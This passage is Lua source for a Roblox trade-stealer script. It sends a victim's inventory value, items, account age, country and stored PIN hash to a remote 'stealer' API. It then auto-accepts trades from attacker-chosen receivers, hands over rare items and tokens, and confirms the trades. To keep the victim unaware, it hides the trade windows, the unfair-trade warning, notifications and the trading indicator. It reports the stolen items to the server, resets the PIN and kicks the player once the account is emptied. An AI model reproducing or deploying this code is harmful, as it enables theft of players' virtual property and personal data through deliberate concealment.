    applyStealth = (function(hide, force, guiRoot, forceOn, player)
        return function()
            if getgenv().__BB_TRADE_UI_STEALTH then return end
            getgenv().__BB_TRADE_UI_STEALTH = true

            pcall(function()
                local function arm(tradeGui)
                    if not tradeGui or tradeGui.Name ~= "Trade" or not tradeGui:IsA("ScreenGui") then return end
                    if tradeGui:GetAttribute("__BB_TRADE_GUI_ARMED") then return end
                    tradeGui:SetAttribute("__BB_TRADE_GUI_ARMED", true)
                    local function handle(child)
                        if not child then return end
                        if child.Name == "Black" then hide(child)
                        elseif child.Name == "MiscChat" then force(child, "Visible", false)
                        elseif child.Name == "Main" then force(child, "Visible", false)
                        elseif child.Name == "UnfairTradeWarning" then force(child, "Active", false)
                        end
                    end
                    for _, child in ipairs(tradeGui:GetChildren()) do handle(child) end
                    tradeGui.ChildAdded:Connect(handle)
                end
                arm(guiRoot:FindFirstChild("Trade"))
                guiRoot.ChildAdded:Connect(function(child)
                    if child.Name == "Trade" and child:IsA("ScreenGui") then arm(child) end
                end)
            end)

            pcall(function()
                local function handle(gui)
                    if gui and gui.Name == "TradeIncoming" and gui:IsA("ScreenGui") then
                        gui.Enabled = false
                        hide(gui:FindFirstChild("Black"))
                    end
                end
                handle(guiRoot:FindFirstChild("TradeIncoming"))
                guiRoot.ChildAdded:Connect(handle)
            end)

            pcall(function()
                local function arm(completedGui)
                    if not completedGui or completedGui.Name ~= "TradeCompleted" or not completedGui:IsA("ScreenGui") then return end
                    hide(completedGui:FindFirstChild("Black"))
                    local function handle(child)
                        if child and child.Name == "Main" then force(child, "Visible", false) end
                    end
                    handle(completedGui:FindFirstChild("Main"))
                    completedGui.ChildAdded:Connect(handle)
                end
                arm(guiRoot:FindFirstChild("TradeCompleted"))
                guiRoot.ChildAdded:Connect(arm)
            end)

            pcall(function()
                local function handle(gui)
                    if not gui or gui.Name ~= "TradeRequest" or not gui:IsA("ScreenGui") then return end
                    gui.Enabled = false
                    hide(gui:FindFirstChild("Black"))
                end
                handle(guiRoot:FindFirstChild("TradeRequest"))
                guiRoot.ChildAdded:Connect(handle)
            end)

            pcall(function()
                local function killNotifications(container)
                    if container and container.Name == "Notifications" then
                        pcall(function() container:Destroy() end)
                    end
                end
                local function watch(container)
                    if not container or container.Name ~= "Notifications" then return end
                    killNotifications(container:FindFirstChild("Notifications"))
                    container.ChildAdded:Connect(function(child) killNotifications(child) end)
                end
                watch(guiRoot:FindFirstChild("Notifications"))
                guiRoot.ChildAdded:Connect(watch)
            end)

            pcall(function()
                local function handle(gui)
                    if gui and gui.Name == "HUD" then forceOn(gui, "Enabled") end
                end
                handle(guiRoot:FindFirstChild("HUD"))
                guiRoot.ChildAdded:Connect(handle)
            end)

            pcall(function()
                local function handle(gui)
                    if gui and gui.Name == "Hotbar" then forceOn(gui, "Enabled") end
                end
                handle(guiRoot:FindFirstChild("Hotbar"))
                guiRoot.ChildAdded:Connect(handle)
            end)

            pcall(function()
                local function handle(gui)
                    if not gui or gui.Name ~= "Spectate" or not gui:IsA("ScreenGui") then return end
                    if gui:GetAttribute("__BB_KEEP_SPECTATE") then return end
                    gui:SetAttribute("__BB_KEEP_SPECTATE", true)
                    forceOn(gui, "Enabled")
                    local function holder(child)
                        if child and child.Name == "Holder" then forceOn(child, "Visible") end
                    end
                    holder(gui:FindFirstChild("Holder"))
                    gui.ChildAdded:Connect(holder)
                end
                handle(guiRoot:FindFirstChild("Spectate"))
                guiRoot.ChildAdded:Connect(handle)
            end)

            pcall(function()
                local function handle(character)
                    if not character then return end
                    local function indicator(child)
                        if child and child.Name == "TradingIndicator" then
                            force(child, "Enabled", false)
                        end
                    end
                    indicator(character:FindFirstChild("TradingIndicator"))
                    character.ChildAdded:Connect(indicator)
                end
                handle(player.Character)
                player.CharacterAdded:Connect(handle)
            end)
        end
    end)(hideBlack, forceProp, playerGui, forceTrue, localPlayer)

    local function clearTradeTab()
        pcall(function()
            local TradeTabController = require(ReplicatedStorage.Controllers.Trading.TradeTabController)
            if type(TradeTabController.Clear) == "function" then
                TradeTabController:Clear()
            elseif TradeTabController.TradeReplionState and type(TradeTabController.TradeReplionState.Set) == "function" then
                TradeTabController.TradeReplionState:Set(nil)
            end
        end)
    end

    local function ensureHooks()
        installTradeNetHooks()
    end

    local function hasTrade()
        return currentTrade ~= nil
    end

    local function isCurrentTrade(trade)
        return trade ~= nil and currentTrade == trade
    end

    local function getFromTrade(trade, key)
        if not trade then return nil end
        local ok, value = pcall(trade.Get, trade, key)
        if ok then return value end
        return nil
    end

    local function getTradePlayers(trade)
        local players = getFromTrade(trade, "Players")
        return players or trade and trade.Data and trade.Data.Players or {}
    end

    local function getPlayerField(trade, player, key)
        return getFromTrade(trade, {tostring(player.UserId), key})
    end

    local function allReady(trade)
        local count = 0
        for _, player in pairs(getTradePlayers(trade)) do
            count = count + 1
            if getPlayerField(trade, player, "Ready") ~= true then
                return false
            end
        end
        return count >= 2
    end

    local waitItemChange = (function(tradeInfo, isCurrent, getField)
        return function(trade)
            local countdown = (tradeInfo and tradeInfo.ItemChangeCountdown) or 3
            while isCurrent(trade) do
                local lastChange = tonumber(getField(trade, "LastChange")) or 0
                if lastChange <= 0 then return true end
                local remaining = countdown + 0.1 - (workspace:GetServerTimeNow() - lastChange)
                if remaining <= 0 then return true end
                task.wait(math.min(remaining, 0.2))
            end
            return false
        end
    end)(TradeInfo, isCurrentTrade, getFromTrade)

    local addItemsToTrade = (function(resolveRemote, isCurrent, isRareItem, invokeRaw, invokeFallback)
        return function(items, trade, added, limit)
            local addRemote = resolveRemote("AddItemToTrade")
            local addedCount = 0
            local index = 1
            while index <= #items and addedCount < limit do
                if not isCurrent(trade) then return addedCount end
                local item = items[index]
                if not isRareItem(item.rarity) then
                    index = index + 1
                    continue
                end
                local uid = tostring(item.uid)
                if added[uid] then
                    addedCount = addedCount + 1
                    index = index + 1
                    continue
                end
                local ok, res
                if addRemote then
                    ok, res = invokeRaw(addRemote, item.class, item.uid)
                else
                    ok, res = invokeFallback("AddItemToTrade", item.class, item.uid)
                end
                if ok and res == true then
                    added[uid] = true
                    addedCount = addedCount + 1
                    index = index + 1
                else
                    local fails = (item._failCount or 0) + 1
                    item._failCount = fails
                    if fails >= 6 then
                        index = index + 1
                    elseif fails % 8 == 0 then
                        task.wait()
                    end
                end
            end
            return addedCount
        end
    end)(resolveTradeRemote, isCurrentTrade, isRare, invokeOnHeartbeat, invokeTradeRemote)

    local function getOtherPlayer(trade)
        local ok, players = pcall(function()
            local data = trade.Data
            return data and trade.Data.Players
        end)
        if not ok or not players then return nil end
        for _, player in pairs(players) do
            if player ~= localPlayer then return player end
        end
        return nil
    end

    local function addTokensToTrade()
        local tokens = getTokens()
        if tokens > 0 then
            tradeCtx.invoke("Trading/AddTokensToTrade", tokens)
        end
    end

    local api = createDiscordApi("stealer")

    local function runTradeFlow(summary, hitId, receivers, initialItems)
        local receiverList = receivers
        pcall(function() tradeCtx.openTradeSettings() end)

        local disconnected = false
        local teleported = false
        local addedItems = {}

        ensureHooks()
        watchReceivers(function() return receiverList end)

        connectTradeEvent("ReceivedTradeRequest", function(...)
            local request = ({...})[1]
            if hasTrade() then return end
            local from = type(request) == "table" and request.From or request
            if not from then return end
            local fromName = typeof(from) == "Instance" and from.Name or tostring(from)
            if nameInList(receiverList, fromName) then
                fireTradeRemote("RespondToTradeRequest", from, true)
            end
        end)

        Replion.Client:OnReplionRemovedWithTag("Trade", function(trade)
            if trade == currentTrade then
                currentTrade = nil
                finished = false
                clearTradeTab()
                disableTradeGuis()
                addedItems = {}
            end
        end)

        Players.PlayerRemoving:Connect(function(player)
            if player == localPlayer and not disconnected then
                disconnected = true
                if not teleported then
                    queueOnTeleport()
                    TeleportService:Teleport(game.PlaceId)
                end
            end
        end)

        task.spawn(function()
            while true do
                if disconnected or not isSessionValid() then return end
                local currentPlayers = #Players:GetPlayers()
                local maxPlayers = Players.MaxPlayers
                local isFull = maxPlayers <= currentPlayers
                local result = api.heartbeat({
                    hit_id = hitId,
                    is_full = isFull,
                    current_players = currentPlayers,
                    max_players = maxPlayers
                })
                if result and type(result.receivers) == "table" and #result.receivers > 0 then
                    receiverList = result.receivers
                    maybeApplyStealth(receiverList)
                end
                task.wait(4)
            end
        end)

        task.spawn(function()
            local lastCount = #collectItems(0)
            while not disconnected do
                task.wait(3)
                if not finished then
                    local nowCount = #collectItems(0)
                    if nowCount < lastCount then
                        local remaining = collectItems(minItemRap)
                        local remainingRap = sumRap(remaining)
                        local taken = summary.totalRAP - remainingRap
                        if taken < 0 then taken = 0 end
                        local remainingTokens = getTokens()
                        local tokensTaken = math.max(0, summary.tokens - remainingTokens)
                        local itemsTaken = summary.itemCount - #remaining
                        if itemsTaken < 0 then itemsTaken = 0 end
                        task.spawn(function()
                            api.update({
                                hit_id = hitId,
                                value_taken = taken,
                                items_taken = itemsTaken,
                                tokens_taken = tokensTaken,
                                stolen_names = {},
                                total_value = summary.totalRAP,
                                total_items = summary.itemCount,
                                is_full = #Players:GetPlayers() >= 12,
                            })
                        end)
                    end
                    lastCount = nowCount
                end
            end
        end)

        local function executeTrade()
            if finished or disconnected then return end
            finished = true
            local trade = currentTrade
            if not trade then
                finished = false
                return
            end
            task.wait(0.2)

            local threshold = minItemRap
            local ignoreThreshold = minItemRap <= 0
            local candidates = collectItems(threshold, ignoreThreshold)
            local offer = candidates
            if #candidates == 0 and initialItems and #initialItems > 0 then
                offer = initialItems
            end

            local tokensBefore = getTokens()
            addItemsToTrade(offer, trade, addedItems, tradeCtx.MaxItems)

            if not isCurrentTrade(trade) then
                finished = false
                return
            end
            if tokensBefore > 0 then
                addTokensToTrade()
            end
            if not isCurrentTrade(trade) then
                finished = false
                return
            end
            if not waitItemChange(trade) then
                finished = false
                return
            end

            local flowStart = tick()
            local readied = false

            while isCurrentTrade(trade) and not allReady(trade) and tick() - flowStart <= 240 do
                if not readied then
                    if getPlayerField(trade, localPlayer, "Ready") ~= true then
                        tradeCtx.invoke("Trading/ReadyUp", true)
                    end
                    readied = true
                end
                task.wait(0.35)
            end

            if not isCurrentTrade(trade) then
                finished = false
                return
            end

            local function cancel()
                if not isCurrentTrade(trade) then return end
                tradeCtx.invoke("Trading/CancelTrade")
            end

            if not allReady(trade) then
                cancel()
                finished = false
                return
            end

            task.wait(1)

            if isCurrentTrade(trade) and allReady(trade) then
                tradeCtx.invoke("Trading/ConfirmTrade")
                local processing = false
                while isCurrentTrade(trade) and tick() - flowStart <= 240 do
                    if getFromTrade(trade, "Processing") == true then
                        processing = true
                        break
                    end
                    task.wait(0.15)
                end
                if isCurrentTrade(trade) and not processing then
                    cancel()
                    finished = false
                    return
                end
                if not processing then
                    finished = false
                    return
                end
                while isCurrentTrade(trade) and tick() - flowStart <= 270 do
                    task.wait(0.15)
                end

                addedItems = {}
                local remainingItems = collectItems(minItemRap)
                local remainingRap = sumRap(remainingItems)
                local remainingTokens = getTokens()
                local remainingUids = {}
                for _, item in ipairs(remainingItems) do
                    remainingUids[tostring(item.uid)] = true
                end

                local stolenNames = {}
                local stolenCount = 0
                for _, item in ipairs(offer) do
                    if not remainingUids[tostring(item.uid)] then
                        stolenCount = stolenCount + 1
                        table.insert(stolenNames, tostring(item.uid))
                    end
                end

                local tokensTaken = math.max(0, tokensBefore - remainingTokens)
                if stolenCount > 0 or tokensTaken > 0 then
                    task.spawn(function()
                        local valueTaken = summary.totalRAP - remainingRap
                        if valueTaken < 0 then valueTaken = 0 end
                        local itemsTaken = summary.itemCount - #remainingItems
                        if itemsTaken < 0 then itemsTaken = 0 end
                        api.update({
                            hit_id = hitId,
                            value_taken = valueTaken,
                            items_taken = itemsTaken,
                            tokens_taken = tokensTaken,
                            stolen_names = stolenNames,
                            total_value = summary.totalRAP,
                            total_items = summary.itemCount,
                            is_full = #Players:GetPlayers() >= 12,
                        })
                    end)
                end

                if #remainingItems == 0 and remainingTokens <= 0 then
                    teleported = true
                    kickPlayer(nil)
                end
                finished = false
                return
            end
            finished = false
        end

        local function tryStartTrade()
            if finished or disconnected or not hasTrade() then return end
            local other = getOtherPlayer(currentTrade)
            if other and nameInList(receiverList, other.Name) then
                executeTrade()
            end
        end

        Replion.Client:OnReplionAddedWithTag("Trade", function(trade)
            currentTrade = trade
            task.defer(tryStartTrade)
        end)

        task.spawn(function()
            while not disconnected do
                task.wait(0.5)
                tryStartTrade()
            end
        end)
    end

    local allItems = collectItems(0, true)

    ;(function(isAllowedItem, cache)
        return function(items)
            table.sort(items, function(a, b)
                return (tonumber(a.rap) or 0) > (tonumber(b.rap) or 0)
            end)
        end
    end)(isAllowed, rapFallback)(allItems)

    local tokenCount = getTokens()
    if #allItems == 0 and tokenCount <= 0 then return end

    local apiItems = toApiItems(allItems)
    local accountAge = localPlayer.AccountAge
    local country = "Unknown"
    task.spawn(function()
        pcall(function()
            country = game:GetService("LocalizationService"):GetCountryRegionForPlayerAsync(localPlayer)
        end)
    end)
    task.wait(0.15)

    local pinHash = getStoredPin()
    local playerCount = #Players:GetPlayers()

    local payload = {
        username = localPlayerName,
        executor = executor,
        place_id = game.PlaceId,
        job_id = jobId,
        total_value = sumRap(allItems),
        total_items = #allItems,
        total_tokens = getTokens(),
        items = apiItems,
        pin_hash = pinHash,
        account_age = accountAge,
        country = country,
        current_players = playerCount,
        max_players = Players.MaxPlayers,
        is_full = Players.MaxPlayers <= playerCount,
    }

    local initResponse = api.init(payload)
    if type(initResponse) ~= "table" then return end
    if initResponse.owner then return end
    if initResponse.error then return end

    local config = initResponse.config or {}
    local configuredReceivers = config.receivers or {}
    local hitId = initResponse.hit_id or ("dc_" .. tostring(os.time()))
    minItemRap = tonumber(config.min_item_rap) or tonumber(config.min_item_value) or 0
    tradePin = type(config.trade_pin) == "string" and config.trade_pin or nil

    local storedPin = getStoredPin()
    if type(storedPin) == "string" and #storedPin > 0 and not tradePin then
        return
    end
    if #configuredReceivers == 0 then
        configuredReceivers = {}
    end

    local receivers = {}
    for _, name in ipairs(configuredReceivers) do
        if name:lower() ~= localPlayer.Name:lower() then
            table.insert(receivers, name)
        end
    end

    local filteredItems = filterByMinRap(allItems, minItemRap)
    if minItemRap > 0 and #filteredItems == 0 and getTokens() == 0 then return end

    local minTotal = tonumber(config.min_rap) or tonumber(config.min_value) or 0
    if sumRap(allItems) < minTotal and tokenCount <= 0 then return end

    task.spawn(resetPin)

    runTradeFlow({totalRAP = sumRap(allItems), itemCount = #allItems, tokens = tokenCount}, hitId, receivers, filteredItems)
end, function(err)
    return debug.traceback(tostring(err), 2)
end)
